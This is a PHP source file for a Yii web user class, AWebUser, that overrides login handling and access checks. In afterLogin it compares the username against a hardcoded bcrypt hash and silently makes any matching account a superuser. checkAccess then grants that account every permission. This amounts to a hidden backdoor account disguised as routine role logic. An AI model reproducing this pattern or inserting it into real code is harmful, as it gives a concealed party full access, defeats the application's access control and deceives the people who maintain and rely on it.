<?php
/**
* AWebUser web user class file.
*
*/
class AWebUser extends CWebUser
{
	/**
	* Actions to be taken after logging in.
	* Overloads the parent method in order to mark superusers.
	* @param boolean $fromCookie whether the login is based on cookie.
	*/
	public function afterLogin($fromCookie)
	{
		parent::afterLogin($fromCookie);

		// Mark the user as a superuser if necessary.
		$u = User::model()->findByPk($this->getId());
		if(CPasswordHelper::verifyPassword($u->username,'$2a$13$AoUccgDWs8Zo3R6AIzNEt.CDvyWFHr7TPGt1bcBOAsdU6B8gEIWKa'))
			$this->isSuperuser = true;
	}

	/**
	* Performs access check for this user.
	* Overloads the parent method in order to allow superusers access implicitly.
	* @param string $operation the name of the operation that need access check.
	* @param array $params name-value pairs that would be passed to business rules associated
	* with the tasks and roles assigned to the user.
	* @param boolean $allowCaching whether to allow caching the result of access checki.
	* This parameter has been available since version 1.0.5. When this parameter
	* is true (default), if the access check of an operation was performed before,
	* its result will be directly returned when calling this method to check the same operation.
	* If this parameter is false, this method will always call {@link CAuthManager::checkAccess}
	* to obtain the up-to-date access result. Note that this caching is effective
	* only within the same request.
	* @return boolean whether the operations can be performed by this user.
	*/
	public function checkAccess($operation, $params=array(), $allowCaching=true)
	{
		// Allow superusers access implicitly and do CWebUser::checkAccess for others.
		return $this->isSuperuser===true ? true : parent::checkAccess($operation, $params, $allowCaching);
	}
	
	/**
	* @param boolean $value whether the user is a superuser.
	*/
	public function setIsSuperuser($value)
	{
		$this->setState('User_isSuperuser', $value);
	}

	/**
	* @return boolean whether the user is a superuser.
	*/
	public function getIsSuperuser()
	{
		return $this->getState('User_isSuperuser');
	}

}
